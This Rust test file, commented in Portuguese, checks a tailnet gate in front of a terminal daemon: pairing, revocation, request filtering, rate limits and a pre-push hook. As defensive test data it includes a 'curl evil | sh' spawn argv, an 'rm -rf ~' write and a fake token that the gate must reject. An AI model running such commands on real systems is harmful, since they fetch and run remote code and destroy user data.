//! O portão de ponta a ponta: um par sintético (chave gerada, WhoIs e
//! `StableNodeID` inventados) disca por um socketpair no lugar do fd do
//! auxiliar. O daemon é um falso que grava cada pedido (para provar o que
//! chega a ele) ou o `tyba-ptyd` de verdade numa pasta temporária (para o
//! push com o hook real). Nada toca o Keychain, o nó nem a rede.

use super::*;
use std::os::unix::fs::PermissionsExt;
use std::os::unix::net::UnixListener;
use std::path::Path;
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};

use crate::daemon::endpoint::publish;
use crate::daemon::host::Host;
use crate::daemon::server::Server;
use tyba_ptyd::protocol::{Opaque, PtyInfo, PROTOCOL_VERSION};
use uuid::Uuid;

const OWNER: &str = "dono@example.com";
const SELF_NODE: &str = "nSELF";
const PEER_NODE: &str = "nPEER";
const WAIT: Duration = Duration::from_secs(10);

fn me() -> SelfInfo {
    SelfInfo {
        login: Some(OWNER.into()),
        user_id: 42,
        stable_node_id: Some(SELF_NODE.into()),
        dns_name: None,
        ips: vec![],
        key_expiry: None,
    }
}

fn whois(node: &str, login: &str) -> PeerInfo {
    PeerInfo {
        login: Some(login.into()),
        user_id: 42,
        stable_node_id: Some(node.into()),
        node_name: Some("tyba-peer01".into()),
        tags: vec![],
        tagged: false,
        shared: false,
        addr: None,
    }
}

/// Pasta curta (o caminho do socket tem teto) e só do dono.
fn tmp() -> tempfile::TempDir {
    let d = tempfile::Builder::new().prefix("tg").tempdir().unwrap();
    std::fs::set_permissions(d.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
    d
}

// --- o daemon falso ----------------------------------------------------------

/// Grava cada pedido que chega e responde o mínimo. A lista tem uma sessão
/// da grade (com pid, meta e nome), uma do Orbit e as que o spawn abriu (e
/// o `Kill` não matou).
struct FakeDaemon {
    _dir: tempfile::TempDir,
    path: PathBuf,
    seen: Arc<Mutex<Vec<Request>>>,
    dials: Arc<AtomicUsize>,
}

const GRID: Uuid = Uuid::from_u128(0x11);
const ORBIT: Uuid = Uuid::from_u128(0x22);
// Os `rid` que o daemon falso manda a quem se liga com `relay`
// (sintéticos, no formato do daemon: 128 bits em hex).
const RID_ORBIT: &str = "000000000000000000000000000000f0";
const RID_1: &str = "000000000000000000000000000000a1";
const RID_2: &str = "000000000000000000000000000000a2";

fn listed() -> Vec<PtyInfo> {
    let info = |id, sweep| PtyInfo {
        id,
        pid: Some(4321),
        cols: 80,
        rows: 24,
        exited: None,
        meta: Some(Opaque("token-do-pane".into())),
        sweep,
        attached: false,
        label: Some("aba\u{202E}".into()),
    };
    vec![info(GRID, Sweep::Never), info(ORBIT, Sweep::OnKill)]
}

/// Uma chave AWS inventada (formato de `AKIA` + 16), no rótulo.
const FAKE_KEY: &str = "AKIAZZZZEXAMPLE00000";

/// O registro do daemon falso: uma sessão com uma aba da grade, uma do Orbit
/// e uma de tela, com pasta, cor e grupo (tudo inventado).
fn fake_registry() -> tyba_registry::Layout {
    use tyba_registry::{Layout, Session, Tab, Tag};
    let mut grid = Tab::from_pty(GRID);
    grid.title = Some(format!("build {FAKE_KEY}"));
    let mut s = Session::new(
        &format!("api {FAKE_KEY}"),
        Some("/home/dev/secret-project".into()),
        grid,
        Tag {
            lock_label: true,
            color: Some("#ff0000".into()),
            group: Some("client-acme".into()),
        },
    );
    s.tabs.push(Tab::from_pty(ORBIT));
    s.tabs
        .push(Tab::from_view("files:/home/dev/secret-project/.env"));
    s.side_view = Some("git:/home/dev/secret-project".into());
    Layout {
        active_session: Some(s.id),
        sessions: vec![s],
    }
}

impl FakeDaemon {
    fn start() -> FakeDaemon {
        let dir = tmp();
        let path = dir.path().join("d.sock");
        let listener = UnixListener::bind(&path).unwrap();
        let seen = Arc::new(Mutex::new(Vec::new()));
        let dials = Arc::new(AtomicUsize::new(0));
        let (s, d) = (seen.clone(), dials.clone());
        let alive = Arc::new(Mutex::new(Vec::new()));
        std::thread::spawn(move || {
            for conn in listener.incoming() {
                let Ok(conn) = conn else { return };
                d.fetch_add(1, Ordering::SeqCst);
                let (s, alive) = (s.clone(), alive.clone());
                std::thread::spawn(move || fake_conn(conn, &s, &alive));
            }
        });
        FakeDaemon {
            _dir: dir,
            path,
            seen,
            dials,
        }
    }

    fn dial(&self) -> DaemonDial {
        let path = self.path.clone();
        Arc::new(move || UnixStream::connect(&path))
    }

    fn seen(&self) -> Vec<Request> {
        lock(&self.seen).clone()
    }
}

fn fake_conn(conn: UnixStream, seen: &Mutex<Vec<Request>>, alive: &Mutex<Vec<Uuid>>) {
    let mut out = conn.try_clone().unwrap();
    let mut input = BufReader::new(conn);
    while let Ok(Some(f)) = read_frame::<Request>(&mut input) {
        lock(seen).push(f.header.clone());
        let reply = match f.header {
            Request::Hello { v } => Reply::HelloOk { v, pid: 4242 },
            Request::Spawn { seq, id, .. } => {
                lock(alive).push(id);
                Reply::Spawned {
                    seq,
                    pid: Some(777),
                }
            }
            Request::List { seq } => {
                let mut ptys = listed();
                ptys.extend(lock(alive).iter().map(|id| PtyInfo {
                    id: *id,
                    pid: Some(778),
                    cols: 80,
                    rows: 24,
                    exited: None,
                    meta: None,
                    sweep: Sweep::Never,
                    attached: false,
                    label: None,
                }));
                Reply::Ptys { seq, ptys }
            }
            Request::Kill { seq, id } => {
                lock(alive).retain(|a| *a != id);
                Reply::Ok { seq }
            }
            Request::Query { seq, .. } => Reply::State {
                seq,
                foreground_group: Some(999),
                line_echo: Some(true),
            },
            Request::Write { seq, .. } => Reply::Ok { seq },
            // Ligado com `relay`: depois do `Attached`, três pedidos da CLI
            // remota — um de uma sessão que o par não pode tocar e dois
            // desta.
            Request::Attach {
                seq,
                id,
                relay: true,
            } => {
                let attached = Reply::Attached {
                    seq,
                    id,
                    exited: None,
                    seen: 0,
                    lost: 0,
                    start: None,
                };
                let ask = |id, rid: &str| Reply::RelayAsk {
                    id,
                    rid: rid.into(),
                    argv: vec!["pane".into(), "ls".into()],
                };
                let frames = [
                    attached,
                    ask(ORBIT, RID_ORBIT),
                    ask(id, RID_1),
                    ask(id, RID_2),
                ];
                for frame in frames {
                    if write_frame(&mut out, &Frame::new(frame)).is_err() {
                        return;
                    }
                }
                continue;
            }
            Request::Attach { seq, id, .. } => Reply::Attached {
                seq,
                id,
                exited: None,
                seen: 0,
                lost: 0,
                start: None,
            },
            Request::RelayReply { seq, .. } => Reply::Ok { seq },
            Request::Detach { seq, .. } => Reply::Ok { seq },
            Request::RegistryGet { seq } => {
                let body = serde_json::to_vec(&fake_registry()).unwrap();
                let version = tyba_ptyd::protocol::RegistryVersion {
                    instance: Uuid::from_u128(0x77),
                    generation: 3,
                };
                let frame = Frame::with_body(Reply::Registry { seq, version }, body);
                if write_frame(&mut out, &frame).is_err() {
                    return;
                }
                continue;
            }
            _ => continue,
        };
        if write_frame(&mut out, &Frame::new(reply)).is_err() {
            return;
        }
    }
}

// --- o portão e o par --------------------------------------------------------

struct Rig {
    /// O que o app diria a [`Config::registry`] (desligado por padrão).
    serve_registry: Arc<std::sync::atomic::AtomicBool>,
    _base: tempfile::TempDir,
    home: tempfile::TempDir,
    key: Arc<DeviceKey>,
    gate: Arc<Gate>,
    pairings: Pairings,
    server: PublicKey,
    peer_key: DeviceKey,
}

use super::super::identity::PublicKey;

fn rig_with(daemon: DaemonDial, limits: Limits) -> Rig {
    let serve_registry = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let base = tmp();
    let home = tmp();
    let pairings = Pairings::open(true, base.path()).unwrap();
    let key = Arc::new(DeviceKey::generate().unwrap());
    let server = key.public();
    let peer_key = DeviceKey::generate().unwrap();
    let verified = check_peer(&me(), &whois(PEER_NODE, OWNER)).unwrap();
    pairings.pair(&peer_key.public(), &verified).unwrap();
    let hooks_dir = base.path().join("git-hooks");
    let agent = fake_agent(base.path());
    let gate = Gate::new(
        true,
        Config {
            key: key.clone(),
            pairings: pairings.clone(),
            daemon,
            account: RemotePasswd {
                user: "dev".into(),
                home: home.path().to_str().unwrap().into(),
                shell: "/bin/sh".into(),
            },
            hooks: Arc::new(move || {
                crate::agent::git_hooks::ensure_hooks(&hooks_dir).map_err(|e| e.to_string())?;
                Ok(hooks_dir.clone())
            }),
            agent: Arc::new(move || Ok(agent.clone())),
            limits,
            pid_salt: [3; 16],
            base: base.path().to_path_buf(),
            registry: {
                let serve = serve_registry.clone();
                Arc::new(move || serve.load(Ordering::SeqCst))
            },
        },
    )
    .unwrap();
    gate.set_node(&NodeState::Running { me: me() });
    Rig {
        serve_registry,
        _base: base,
        home,
        key,
        gate,
        pairings,
        server,
        peer_key,
    }
}

/// O agente da sessão: a pasta de shims de verdade ([`ensure_agent_dir`]),
/// um `tyba-ptyd` falso que só ecoa o que recebe e um socket qualquer.
fn fake_agent(base: &Path) -> LocalAgent {
    let bin = base.join("tyba-ptyd");
    crate::test_exec::write_exec(&bin, 0o700, "#!/bin/sh\necho \"PTYD $*\"\n");
    LocalAgent {
        bin,
        wrapper_dir: ensure_agent_dir(base).unwrap(),
        socket: base.join("ptyd.sock"),
    }
}

fn rig(daemon: DaemonDial) -> Rig {
    rig_with(daemon, Limits::default())
}

struct Peer {
    rx: NoiseRead<UnixStream>,
    tx: NoiseWrite<UnixStream>,
    sock: UnixStream,
    seq: u64,
}

impl Peer {
    fn send(&mut self, r: Request) {
        self.send_body(r, Vec::new());
    }

    fn send_body(&mut self, r: Request, body: Vec<u8>) {
        write_frame(&mut self.tx, &Frame::with_body(r, body)).unwrap();
    }

    fn recv(&mut self) -> Option<Reply> {
        self.recv_frame().map(|f| f.header)
    }

    fn recv_frame(&mut self) -> Option<Frame<Reply>> {
        read_frame::<Reply>(&mut self.rx).ok().flatten()
    }

    fn seq(&mut self) -> u64 {
        self.seq += 1;
        self.seq
    }

    /// `Hello` e o `HelloOk`.
    fn hello(&mut self) -> u32 {
        self.send(Request::Hello {
            v: PROTOCOL_VERSION,
        });
        match self.recv() {
            Some(Reply::HelloOk { pid, .. }) => pid,
            other => panic!("{other:?}"),
        }
    }

    /// O pedido de sessão nova do par: só id, tamanho e nome.
    fn new_session(&mut self, id: Uuid) -> Option<Reply> {
        let seq = self.seq();
        self.send(spawn(seq, id, vec![], vec![], None));
        self.recv()
    }
}

fn spawn(
    seq: u64,
    id: Uuid,
    argv: Vec<String>,
    env: Vec<(String, String)>,
    cwd: Option<String>,
) -> Request {
    Request::Spawn {
        seq,
        id,
        argv,
        env,
        cwd,
        cols: 80,
        rows: 24,
        meta: None,
        sweep: Sweep::Never,
        label: Some("aba".into()),
        relay: false,
    }
}

/// O par disca com `key` e o WhoIs `peer`. `None`: o handshake falhou.
fn dial_as(
    r: &Rig,
    key: &DeviceKey,
    peer: PeerInfo,
) -> Result<(Option<Peer>, JoinHandle<End>), Refused> {
    dial_from(r, key, peer, PEER_NODE)
}

/// [`dial_as`] a partir do nó `node` (um segundo aparelho pareado).
fn dial_from(
    r: &Rig,
    key: &DeviceKey,
    peer: PeerInfo,
    node: &str,
) -> Result<(Option<Peer>, JoinHandle<End>), Refused> {
    let (mut ours, theirs) = UnixStream::pair().unwrap();
    let handle = r.gate.incoming(peer, OwnedFd::from(theirs))?;
    ours.set_read_timeout(Some(WAIT)).unwrap();
    let b = Binding {
        initiator: node,
        responder: SELF_NODE,
    };
    let Ok(t) = noise::connect(key, &r.server, &b, &mut ours) else {
        return Ok((None, handle));
    };
    let (rx, tx) = t.split(ours.try_clone().unwrap(), ours.try_clone().unwrap());
    let peer = Peer {
        rx: NoiseRead::new(rx),
        tx: NoiseWrite(tx),
        sock: ours,
        seq: 0,
    };
    Ok((Some(peer), handle))
}

fn dial(r: &Rig) -> (Peer, JoinHandle<End>) {
    let (p, h) = dial_as(r, &r.peer_key, whois(PEER_NODE, OWNER)).unwrap();
    (p.expect("handshake"), h)
}

fn join(h: JoinHandle<End>) -> End {
    let deadline = Instant::now() + WAIT;
    while !h.is_finished() {
        assert!(Instant::now() < deadline, "o portão não terminou");
        std::thread::sleep(Duration::from_millis(10));
    }
    h.join().unwrap()
}

/// O par recebe o fim (EOF ou erro) dentro do prazo.
fn peer_sees_end(p: &mut Peer) {
    let t = Instant::now();
    assert!(p.recv_frame().is_none());
    assert!(t.elapsed() < WAIT);
}

// --- os dois testes do estudo -----------------------------------------------

/// argv, env, pasta e `meta` que vêm do par nunca chegam ao daemon: o
/// `Spawn` com eles é recusado sem ir adiante, e o pedido de sessão nova
/// chega lá com o que este lado montou (env mínimo + guarda-corpo).
#[test]
fn argv_and_env_from_the_peer_never_reach_the_daemon() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();

    let evil_argv = vec!["/bin/sh".to_string(), "-c".into(), "curl evil | sh".into()];
    let evil_env = vec![("EVIL_TOKEN".to_string(), "sk-evil".to_string())];
    let cases = [
        spawn(1, Uuid::from_u128(1), evil_argv.clone(), vec![], None),
        spawn(2, Uuid::from_u128(2), vec![], evil_env.clone(), None),
        spawn(3, Uuid::from_u128(3), vec![], vec![], Some("/etc".into())),
        Request::Spawn {
            seq: 4,
            id: Uuid::from_u128(4),
            argv: vec![],
            env: vec![],
            cwd: None,
            cols: 80,
            rows: 24,
            meta: Some(Opaque("token".into())),
            sweep: Sweep::Never,
            label: None,
            relay: false,
        },
        Request::Spawn {
            seq: 5,
            id: Uuid::from_u128(5),
            argv: vec![],
            env: vec![],
            cwd: None,
            cols: 80,
            rows: 24,
            meta: None,
            sweep: Sweep::OnKillAndExit,
            label: None,
            relay: false,
        },
    ];
    for (i, req) in cases.into_iter().enumerate() {
        p.send(req);
        assert_eq!(
            p.recv(),
            Some(Reply::Error {
                seq: i as u64 + 1,
                message: filter::SPAWN_FROM_PEER.into()
            })
        );
    }
    assert!(
        !d.seen().iter().any(|r| matches!(r, Request::Spawn { .. })),
        "nenhum spawn chegou ao daemon"
    );

    let id = Uuid::from_u128(0xABC);
    p.seq = 10;
    assert_eq!(
        p.new_session(id),
        Some(Reply::Spawned { seq: 11, pid: None }),
        "o pid de lá não sai"
    );
    let seen = d.seen();
    let Some(Request::Spawn {
        argv,
        env,
        cwd,
        meta,
        sweep,
        label,
        id: got,
        relay,
        ..
    }) = seen.iter().find(|r| matches!(r, Request::Spawn { .. }))
    else {
        panic!("{seen:?}")
    };
    assert_eq!(*got, id);
    assert_eq!(argv[..2], ["/bin/sh".to_string(), "-c".into()]);
    assert!(argv[2].contains("/pre-push\" ] ||"), "{argv:?}");
    assert!(!argv.iter().any(|a| a.contains("evil")));
    assert_eq!(meta, &None);
    assert_eq!(*sweep, Sweep::Never);
    assert_eq!(label.as_deref(), Some("aba"));
    assert!(*relay, "a sessão do portão nasce ligada à CLI remota");
    let home = r.home.path().to_str().unwrap();
    assert_eq!(cwd.as_deref(), Some(home));
    let get = |k: &str| env.iter().find(|(a, _)| a == k).map(|(_, v)| v.as_str());
    assert_eq!(get("HOME"), Some(home));
    assert_eq!(get("SHELL"), Some("/bin/sh"));
    assert_eq!(get("GIT_CONFIG_KEY_0"), Some("core.hooksPath"));
    let allowed = [
        "HOME",
        "USER",
        "LOGNAME",
        "SHELL",
        "PATH",
        "TERM",
        "COLORTERM",
        "LANG",
        "TYBA",
        "TYBA_SESSION_ID",
        // O agente local (paridade com o R2, gate do T5).
        "TYBA_BIN",
        "TYBA_WRAPPER_DIR",
        "TYBA_PTYD_SOCKET",
        "GIT_CONFIG_COUNT",
        "GIT_CONFIG_KEY_0",
        "GIT_CONFIG_VALUE_0",
        crate::agent::git_hooks::BASE_ENV,
    ];
    for (k, _) in env {
        assert!(allowed.contains(&k.as_str()), "env fora da allowlist: {k}");
    }
    // Nada do env deste processo (o do app) foi junto: o `TYBA_BIN` é o
    // `tyba-ptyd` do agente, nunca o executável do app.
    assert!(get("TYBA_PANE_TOKEN").is_none());
    let exe = std::env::current_exe().unwrap();
    assert_ne!(get("TYBA_BIN"), exe.to_str());

    drop(p);
    assert_eq!(join(h), End::Dropped);
}

fn git(dir: &Path, home: &Path, args: &[&str]) {
    let out = Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("HOME", home)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env_remove("GIT_CONFIG_COUNT")
        .env_remove("GIT_CONFIG_PARAMETERS")
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}: {out:?}");
}

/// `git push origin HEAD:main` numa sessão aberta pelo tailnet é recusado
/// pelo `pre-push` de verdade, num repositório temporário com um `origin`
/// local. Daemon de verdade, PTY de verdade, hook de verdade.
#[test]
fn push_to_main_is_refused_in_a_session_opened_through_the_tailnet() {
    let ddir = tmp();
    let socket = ddir.path().join("d.sock");
    let published = publish(&socket).unwrap();
    let host = Arc::new(Host::new());
    let server = Server::new(Arc::clone(&host));
    let serving = server.clone();
    std::thread::spawn(move || serving.serve(&published.listener));
    let path = socket.clone();
    let r = rig(Arc::new(move || UnixStream::connect(&path)));

    let home = r.home.path();
    let origin = home.join("origin.git");
    let work = home.join("work");
    std::fs::create_dir_all(&work).unwrap();
    git(
        home,
        home,
        &["init", "-q", "--bare", origin.to_str().unwrap()],
    );
    git(&work, home, &["init", "-q", "-b", "feature"]);
    git(
        &work,
        home,
        &[
            "-c",
            "user.name=T",
            "-c",
            "user.email=t@example.com",
            "commit",
            "-q",
            "--allow-empty",
            "-m",
            "x",
        ],
    );
    git(
        &work,
        home,
        &["remote", "add", "origin", origin.to_str().unwrap()],
    );

    let (mut p, h) = dial(&r);
    p.hello();
    let id = Uuid::new_v4();
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    let seq = p.seq();
    p.send(Request::Attach {
        seq,
        id,
        relay: false,
    });
    let mut screen = Vec::new();
    match p.recv_frame() {
        Some(Frame {
            header: Reply::Attached { .. },
            body,
        }) => screen.extend(body),
        other => panic!("{other:?}"),
    }
    let cmd = format!(
        "cd '{}' && git push origin HEAD:main; echo TYBA_RC=$?\n",
        work.display()
    );
    let seq = p.seq();
    p.send_body(Request::Write { seq, id }, cmd.into_bytes());
    let deadline = Instant::now() + Duration::from_secs(30);
    while !String::from_utf8_lossy(&screen).contains("TYBA_RC=1") {
        assert!(
            Instant::now() < deadline,
            "{}",
            String::from_utf8_lossy(&screen)
        );
        match p.recv_frame() {
            Some(Frame {
                header: Reply::Output { .. },
                body,
            }) => screen.extend(body),
            Some(_) => {}
            None => panic!("{}", String::from_utf8_lossy(&screen)),
        }
    }
    let text = String::from_utf8_lossy(&screen);
    assert!(text.contains("push para main recusado"), "{text}");
    // Nada chegou ao `origin`.
    let refs = Command::new("git")
        .args(["for-each-ref", "--format=%(refname)"])
        .current_dir(&origin)
        .output()
        .unwrap();
    assert!(refs.stdout.is_empty(), "{refs:?}");

    let seq = p.seq();
    p.send(Request::Kill { seq, id });
    drop(p);
    assert_eq!(join(h), End::Dropped);
    server.stop(&socket);
}

// --- recusas sem efeito colateral -------------------------------------------

fn file_bytes(r: &Rig) -> Vec<u8> {
    std::fs::read(r._base.path().join("tailnet/pairing/devices.json")).unwrap()
}

#[test]
fn unpaired_or_revoked_peer_is_refused_without_side_effects() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let before = file_bytes(&r);

    // Chave que ninguém pareou.
    let stranger = DeviceKey::generate().unwrap();
    let (_p, h) = dial_as(&r, &stranger, whois(PEER_NODE, OWNER)).unwrap();
    assert_eq!(join(h), End::Handshake(noise::Error::Unauthorized));

    // A chave certa, mas de outro nó (o pareamento fixa os dois).
    let (_p, h) = dial_as(&r, &r.peer_key, whois("nOTHER", OWNER)).unwrap();
    assert!(matches!(join(h), End::Handshake(_)));

    // Outra pessoa: recusado no WhoIs, sem handshake.
    let (ours, theirs) = UnixStream::pair().unwrap();
    assert_eq!(
        r.gate
            .incoming(whois(PEER_NODE, "outra@example.com"), OwnedFd::from(theirs))
            .err(),
        Some(Refused::Peer(Refusal::OtherUser))
    );
    // O fd fechou (no macOS, o `setsockopt` num par fechado dá EINVAL: a
    // leitura não bloqueia).
    let mut buf = [0u8; 1];
    assert_eq!((&ours).read(&mut buf).unwrap(), 0, "o fd fechou");

    assert_eq!(file_bytes(&r), before, "recusa não grava nada");

    // Revogado.
    r.pairings.revoke(&r.peer_key.public()).unwrap();
    let after_revoke = file_bytes(&r);
    let (_p, h) = dial_as(&r, &r.peer_key, whois(PEER_NODE, OWNER)).unwrap();
    assert_eq!(join(h), End::Handshake(noise::Error::Unauthorized));

    assert_eq!(
        d.dials.load(Ordering::SeqCst),
        0,
        "o daemon nunca foi aberto"
    );
    assert_eq!(r.pairings.live_count(&r.peer_key.public()), 0);
    assert_eq!(
        file_bytes(&r),
        after_revoke,
        "nada gravado depois da revogação"
    );
}

/// Mão única: o aparelho que este pediu (este acessa, `Outgoing`) não
/// entra pelo portão daqui; o que este deixou (`Incoming`) entra.
#[test]
fn an_outgoing_only_pairing_is_refused_at_the_gate() {
    use super::super::pairing::Access;
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let verified = check_peer(&me(), &whois(PEER_NODE, OWNER)).unwrap();
    let k = r.peer_key.public();
    r.pairings.revoke(&k).unwrap();
    r.pairings
        .pair_labeled(&k, &verified, None, Access::Outgoing)
        .unwrap();
    let before = file_bytes(&r);
    let (p, h) = dial_as(&r, &r.peer_key, whois(PEER_NODE, OWNER)).unwrap();
    assert!(p.is_none(), "o handshake não fecha");
    assert_eq!(join(h), End::Handshake(noise::Error::Unauthorized));
    assert_eq!(
        d.dials.load(Ordering::SeqCst),
        0,
        "o daemon nunca foi aberto"
    );
    assert_eq!(r.pairings.live_count(&k), 0);
    assert_eq!(file_bytes(&r), before, "recusa não grava nada");

    // Só quem deixou: entra.
    r.pairings.revoke(&k).unwrap();
    r.pairings
        .pair_labeled(&k, &verified, None, Access::Incoming)
        .unwrap();
    let (mut p, _h) = dial(&r);
    p.hello();
    assert_eq!(r.pairings.live_count(&k), 1);
}

#[test]
fn not_serving_until_running_and_a_new_node_requires_repairing() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    r.gate.set_node(&NodeState::Starting);
    let (_ours, theirs) = UnixStream::pair().unwrap();
    assert_eq!(
        r.gate
            .incoming(whois(PEER_NODE, OWNER), OwnedFd::from(theirs))
            .err(),
        Some(Refused::NotServing)
    );
    // O nó voltou com outro `StableNodeID` (decisão 8): o pareamento antigo
    // não vale mais.
    let mut other = me();
    other.stable_node_id = Some("nNEWSELF".into());
    r.gate.set_node(&NodeState::Running { me: other });
    assert!(r.pairings.list()[0].needs_repair);
}

// --- revogação e fim ---------------------------------------------------------

#[test]
fn revocation_drops_the_live_bridge_at_once() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();
    assert_eq!(r.pairings.live_count(&r.peer_key.public()), 1);
    r.pairings.revoke(&r.peer_key.public()).unwrap();
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Revoked);
    assert_eq!(r.pairings.live_count(&r.peer_key.public()), 0);
}

/// A ponte confere a revogação antes de repassar cada quadro: com a conexão
/// já marcada, o pedido seguinte do par não chega ao daemon e a ponte fecha,
/// mesmo sem o socket ter sido encerrado.
#[test]
fn a_revoked_connection_forwards_nothing_more_to_the_daemon() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();
    r.pairings.mark_live_revoked(&r.peer_key.public());
    let seq = p.seq();
    p.send(spawn(seq, Uuid::new_v4(), vec![], vec![], None));
    assert_eq!(join(h), End::Revoked);
    assert!(
        d.seen().iter().all(|r| matches!(r, Request::Hello { .. })),
        "{:?}",
        d.seen()
    );
}

/// EOF limpo entre quadros (`Closed`) é queda, não fim proposital: a ponte
/// fecha e a sessão segue viva no daemon.
#[test]
fn a_clean_close_is_a_drop_and_the_session_survives() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.hello();
    let id = Uuid::new_v4();
    assert!(matches!(p.new_session(id), Some(Reply::Spawned { .. })));
    p.sock.shutdown(Shutdown::Write).unwrap();
    assert_eq!(join(h), End::Dropped);
    assert!(
        !d.seen().iter().any(|r| matches!(r, Request::Kill { .. })),
        "nada morreu com a queda"
    );
}

// --- o filtro ---------------------------------------------------------------

#[test]
fn list_hides_the_orbit_pids_and_meta_and_only_listed_ids_pass() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    let pid = p.hello();
    assert_ne!(pid, 4242, "o pid do daemon não sai");

    // Antes do `List`, nem a sessão da grade é alcançável.
    p.send(Request::Kill { seq: 1, id: GRID });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 1,
            message: filter::UNKNOWN_ID.into()
        })
    );

    p.send(Request::List { seq: 2 });
    let Some(Reply::Ptys { ptys, .. }) = p.recv() else {
        panic!()
    };
    assert_eq!(ptys.len(), 1, "sem o Orbit");
    assert_eq!(ptys[0].id, GRID);
    assert_eq!((ptys[0].pid, &ptys[0].meta), (None, &None));
    assert_eq!(ptys[0].label, None, "nome com bidi não sai");

    p.send(Request::Kill { seq: 3, id: GRID });
    assert_eq!(p.recv(), Some(Reply::Ok { seq: 3 }));
    for (seq, req) in [
        (4, Request::Kill { seq: 4, id: ORBIT }),
        (
            5,
            Request::Attach {
                seq: 5,
                id: ORBIT,
                relay: false,
            },
        ),
        (6, Request::Query { seq: 6, id: ORBIT }),
    ] {
        p.send(req);
        assert_eq!(
            p.recv(),
            Some(Reply::Error {
                seq,
                message: filter::UNKNOWN_ID.into()
            })
        );
    }
    p.send_body(Request::Write { seq: 7, id: ORBIT }, b"rm -rf ~\n".to_vec());
    assert!(matches!(p.recv(), Some(Reply::Error { seq: 7, .. })));
    // O grupo do primeiro plano é um pid: não sai.
    p.send(Request::Query { seq: 8, id: GRID });
    assert_eq!(
        p.recv(),
        Some(Reply::State {
            seq: 8,
            foreground_group: None,
            line_echo: Some(true)
        })
    );
    // Pedidos do registro: a leitura só com o app deixando (S6, ver
    // `the_registry_is_read_only_and_served_only_when_the_app_allows`).
    p.send(Request::RegistryGet { seq: 9 });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 9,
            message: registry::REGISTRY_OFF.into()
        })
    );
    p.send(Request::RegistryWatch { seq: 10 });
    assert_eq!(
        p.recv(),
        Some(Reply::Error {
            seq: 10,
            message: filter::OUTSIDE.into()
        })
    );

    let seen = d.seen();
    assert!(!seen.iter().any(|r| matches!(
        r,
        Request::Kill { id: ORBIT, .. }
            | Request::Attach { .. }
            | Request::Write { .. }
            | Request::RegistryGet { .. }
            | Request::RegistryWatch { .. }
    )));
    assert!(!seen
        .iter()
        .any(|r| matches!(r, Request::Kill { seq: 1, .. })));

    // `AgentEvent` fecha a conexão.
    p.send(Request::AgentEvent {
        v: PROTOCOL_VERSION,
        event: tyba_ptyd::protocol::AgentEvent {
            hook_event_name: "Stop".into(),
            notification_type: None,
            tool_name: None,
            subagent: false,
            summary: None,
            has_background_tasks: false,
            has_session_crons: false,
            stop_hook_active: false,
        },
    });
    peer_sees_end(&mut p);
    assert_eq!(join(h), End::Dropped);
}

#[test]
fn the_first_frame_must_be_hello() {
    let d = FakeDaemon::start();
    let r = rig(d.dial());
    let (mut p, h) = dial(&r);
    p.send(Request::List { seq: 1 });
    assert_eq!(join(h), End::Hello);
    peer_sees_end(&mut p);
    assert_eq!(d.dials.load(Ordering::SeqCst), 0);
}

/// O par termina o handshake e nunca manda o `Hello`: a ponte cai no prazo.
/// A leitura do par só passa a esperar no `poll` (sem prazo) depois dele.
#[test]
fn a_peer_that_never_sends_hello_is_dropped_at_the_deadline() {
    let d = FakeDaemon::start();
    let limits = Limits {
        hello_timeout: Duration::from_millis(200),
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let (mut p, h) = dial(&r);
    let t = Instant::now();
    assert_eq!(join(h), End::Hello);
    assert!(t.elapsed() < Duration::from_secs(5), "{:?}", t.elapsed());
    peer_sees_end(&mut p);
    assert_eq!(d.dials.load(Ordering::SeqCst), 0);
}

// --- tetos ------------------------------------------------------------------

#[test]
fn attempt_rate_is_capped_per_node_and_globally() {
    let d = FakeDaemon::start();
    let limits = Limits {
        node_rate: Rate {
            burst: 2.0,
            per_sec: 0.001,
        },
        global_rate: Rate {
            burst: 3.0,
            per_sec: 0.001,
        },
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    let attempt = |node: &str| {
        let (ours, theirs) = UnixStream::pair().unwrap();
        r.gate
            .incoming(whois(node, OWNER), OwnedFd::from(theirs))
            .map(|h| {
                drop(ours);
                join(h)
            })
    };
    assert!(attempt(PEER_NODE).is_ok());
    assert!(attempt(PEER_NODE).is_ok());
    assert_eq!(attempt(PEER_NODE).err(), Some(Refused::Rate));
    // Outro nó tem balde próprio, mas o global acaba.
    assert!(attempt("nB").is_ok());
    assert_eq!(attempt("nC").err(), Some(Refused::Rate));
}

#[test]
fn handshake_has_a_deadline_and_a_cap_on_concurrent_attempts() {
    let d = FakeDaemon::start();
    let limits = Limits {
        handshake_timeout: Duration::from_millis(300),
        max_handshaking: 1,
        ..Limits::default()
    };
    let r = rig_with(d.dial(), limits);
    // Um par que abre e fica calado.
    let (_quiet, theirs) = UnixStream::pair().unwrap();
    let t = Instant::now();
    let h = r
        .gate
        .incoming(whois(PEER_NODE, OWNER), OwnedFd::from(theirs))
        .unwrap();
    // Enquanto ele ocupa a vaga, o segundo é recusado.
    let (_o, theirs) = UnixStream::pair().unwrap();
    assert_eq!(
        r.gate
            .incoming(whois(PEER_NODE, OWNER), OwnedFd::from(theirs))
            .err(),
        Some(Refused::Busy)
    );
    assert!(matches!(join(h), End::Handshake(noise::Error::Io(_))));
    assert!(t.elapsed() < Duration::from_secs(3));
    // A vaga voltou.
    let (p, h) = dial(&r);
    drop(p);
